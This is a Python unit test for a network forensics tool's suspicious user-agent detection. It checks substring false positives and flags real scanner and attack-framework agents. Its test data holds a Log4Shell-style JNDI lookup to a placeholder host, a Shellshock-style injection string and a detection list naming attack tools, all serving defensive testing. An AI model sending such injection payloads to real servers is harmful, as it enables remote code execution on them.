"""
Forensics reading more than is there, and less.
===============================================
A whole-program review found these: findings raised by a word inside another
word or a server's text read as a login, and findings missed because only
the first candidate was looked at. Each is here with what it was.

Addresses are documentation ranges or made up, and every credential is fake.
"""

import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(1, os.path.dirname(os.path.abspath(__file__)))  # tests/, for _test_support

import _test_support  # noqa: E402,F401

from test_third_review import T0, http_get, tcp  # noqa: E402

PC = '192.168.10.32'
NAS = '192.168.10.21'
SITE = '203.0.113.80'


def forensics():
    from src.forensics import NetworkForensics
    return NetworkForensics()


def found(f, data_type):
    return [d for d in f.sensitive_data if d['data_type'] == data_type]


class TestAnAttackToolsNameInsideAnotherWord(unittest.TestCase):
    """The CRITICAL user agents were looked for anywhere in the header, so a
    game launcher was the Empire attack framework and two apps were botnets."""

    def agents(self, *agents):
        f = forensics()
        for i, agent in enumerate(agents):
            f.analyze_packet(tcp(f'192.168.10.{40 + i}', 50000, SITE, 80,
                                 http_get('example.com', '/', agent), server=80, ts=T0 + i))
        return [(d['risk'], d['evidence']['matched'])
                for d in found(f, 'Suspicious User Agent')]

    def test_a_word_that_only_contains_one(self):
        self.assertEqual(self.agents('AgeOfEmpiresLauncher/2.1', 'SatoriReader/4.0 (iPhone)',
                                     'TsunamiAlertWidget/1.3', 'Zenmap-Docs-Viewer/1.0 unmapped',
                                     'Mozilla/5.0 (X11) Remirai/2', 'PowaspClient/1'), [])

    def test_the_tools_themselves_in_the_forms_they_send(self):
        tools = (('sqlmap/1.8#stable (https://sqlmap.org)', 'sqlmap'),
                 ('Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)', 'nikto'),
                 ('Mozilla/5.0 (compatible; Nmap Scripting Engine; '
                  'https://nmap.org/book/nse.html)', 'nmap'),
                 ('masscan/1.3 (https://github.com/robertdavidgraham/masscan)', 'masscan'),
                 ('DirBuster-1.0-RC1 (http://www.owasp.org/index.php/'
                  'Category:OWASP_DirBuster_Project)', 'dirbuster'),
                 ('Mozilla/5.0 [en] (X11, U; OpenVAS-VT 9.0.3)', 'openvas'),
                 ('Wfuzz/3.1.0', 'wfuzz'), ('Arachni/v1.5.1', 'arachni'),
                 ('Vega/1.0', 'vega/'), ('Tsunami/2.0', 'tsunami'), ('ZmEu', 'zmeu'),
                 ('Mozilla/4.0 (compatible; MSIE 6.0) Cobalt Strike', 'cobalt strike'),
                 ('Mozilla/5.0 ${jndi:ldap://203.0.113.9/a}', '${jndi'),
                 ('() { :; }; /bin/true', '() { :'))
        for agent, matched in tools:
            self.assertEqual(self.agents(agent), [('CRITICAL', matched)], agent)

    def test_an_underscore_or_a_dash_ends_a_name(self):
        self.assertEqual(self.agents('acunetix_wvs_security_test', 'x-nessus-scan/1'),
                         [('CRITICAL', 'acunetix'), ('CRITICAL', 'nessus')])


if __name__ == '__main__':
    unittest.main()
